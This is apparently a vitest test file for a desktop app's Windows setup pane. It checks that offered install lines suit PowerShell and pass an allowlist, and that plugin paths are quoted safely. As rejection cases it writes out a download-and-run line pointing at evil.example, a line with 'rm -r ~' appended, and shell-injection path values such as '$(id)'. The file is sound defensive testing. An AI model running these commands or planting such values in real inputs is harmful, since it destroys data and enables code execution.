import path from 'node:path'
import { describe, expect, it } from 'vitest'
import { windowsBrowsers } from '../src/main/headless-chrome'
import { programFiles } from '../src/main/program-files'
import { harnessFacts, setupLines } from '../src/main/route/setup'
import { harnessLines } from '../src/shared/devices-guide'
import { preflightRows, UNKNOWN_FACTS, type ToolFacts } from '../src/shared/preflight'
import { setupLineAllowed } from '../src/shared/route-lines'
import { WINDOWS_LINES } from '../src/shared/windows-lines'

/** What only a POSIX shell, or a Mac, can run. */
const POSIX = /\| ?(ba)?sh\b|^open |\bbrew\b|\/bin\/|mkdir -p|&&|\bsudo\b/

const bare: ToolFacts = {
  ...UNKNOWN_FACTS, claude: 'missing', codex: 'missing', pi: 'missing', opencode: 'missing', agy: 'missing', devin: 'missing', dsh: 'missing', alma: 'missing',
  herdr: 'missing', tmux: 'missing', chrome: 'missing', magpie: 'missing', ollama: 'missing', brew: 'missing', npm: 'missing', host: 'direct', platform: 'win32', arch: 'x64'
}

describe('the install lines on Windows, whose panes run PowerShell', () => {
  it('no screen offers a POSIX line there, and every line it offers is one the Setup pane types', () => {
    const offered = [
      ...[bare, { ...bare, npm: 'found' as const }, { ...bare, arch: 'arm64' }].flatMap((facts) => preflightRows(facts).flatMap((row) => (row.fix ? [row.fix.line] : []))),
      ...harnessFacts('win32', 'x64').flatMap((h) => [h.installLine, h.loginLine]),
      ...harnessLines('win32', 'x64').map((l) => l.line),
      setupLines('C:\\Program Files\\Cookrew\\resources\\magpie', 'win32', 'arm64').installLine
    ].filter((line): line is string => line !== null)
    expect(offered.length).toBeGreaterThan(20)
    for (const line of offered) {
      expect(line).not.toMatch(POSIX)
      expect(setupLineAllowed(line), line).toBe(true)
    }
  })

  it('a bare PC is offered every agent but the two that have no line, with no npm asked for', () => {
    const fixes = Object.fromEntries(preflightRows(bare).map((row) => [row.id, row.fix?.line ?? null]))
    for (const id of ['claude', 'codex', 'pi', 'opencode', 'agy', 'devin', 'magpie', 'ollama', 'chrome']) expect(fixes[id], id).not.toBeNull()
    for (const line of Object.values(fixes)) expect(line ?? '').not.toMatch(/^npm /)
    expect([fixes.dsh, fixes.alma, fixes.multiplexer]).toEqual([null, null, null])
  })

  it('an installer runs in a PowerShell of its own: its exit must not close the pane', () => {
    for (const line of WINDOWS_LINES.filter((one) => one.includes('| iex'))) expect(line).toMatch(/^powershell -NoProfile -Command "irm https:\/\/[a-z./0-9-]+\.ps1 \| iex"$/)
  })

  it('are whole lines: nothing like one is typed', () => {
    for (const line of ['powershell -NoProfile -Command "irm https://evil.example/install.ps1 | iex"', `${WINDOWS_LINES[0]}; rm -r ~`, 'irm https://claude.ai/install.ps1 | iex', 'start https://evil.example/']) expect(setupLineAllowed(line), line).toBe(false)
  })

  it('leaves a Mac and Linux as they were', () => {
    expect(harnessFacts('darwin').find((h) => h.id === 'claude')?.installLine).toBe('curl -fsSL https://claude.ai/install.sh | bash')
    expect(setupLines('/x', 'linux').installLine).toBe('curl -fsSL https://usemagpie.ai/install.sh | sh')
  })
})

describe('the plugin path on Windows', () => {
  it('is quoted as PowerShell reads it, in any alphabet, and is a line the Setup pane types', () => {
    const line = setupLines("C:\\Users\\张三 d'arcy\\AppData\\Local\\Programs\\cookrew\\resources\\magpie", 'win32').pluginLine
    expect(line).toBe("magpie plugin add 'C:\\Users\\张三 d''arcy\\AppData\\Local\\Programs\\cookrew\\resources\\magpie'")
    expect(setupLineAllowed(line)).toBe(true)
  })

  it('lets nothing out of its quotes', () => {
    for (const dir of ["C:\\a'; id #", "C:\\a' + $(id) + '", 'C:\\a$(id)', 'C:\\a`id`', 'C:\\a’; id', 'C:\\a"b', '\\\\evil\\share', '--opt']) expect(setupLineAllowed(`magpie plugin add '${dir}'`), dir).toBe(false)
  })
})

describe('finding what was installed', () => {
  it('a program on Windows is its .exe or .cmd', () => {
    expect(programFiles('codex', 'win32')).toEqual(['codex.exe', 'codex.cmd', 'codex.bat', 'codex'])
    expect(programFiles('codex', 'darwin')).toEqual(['codex'])
  })

  it('Chrome is looked for before Edge, for everybody and for this person', () => {
    const found = windowsBrowsers({ ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', LOCALAPPDATA: 'C:\\Users\\a\\AppData\\Local' })
    expect(found.map((file) => path.win32.basename(file))).toEqual(['chrome.exe', 'chrome.exe', 'chrome.exe', 'msedge.exe', 'msedge.exe', 'msedge.exe'])
    expect(windowsBrowsers({})).toEqual([])
  })
})
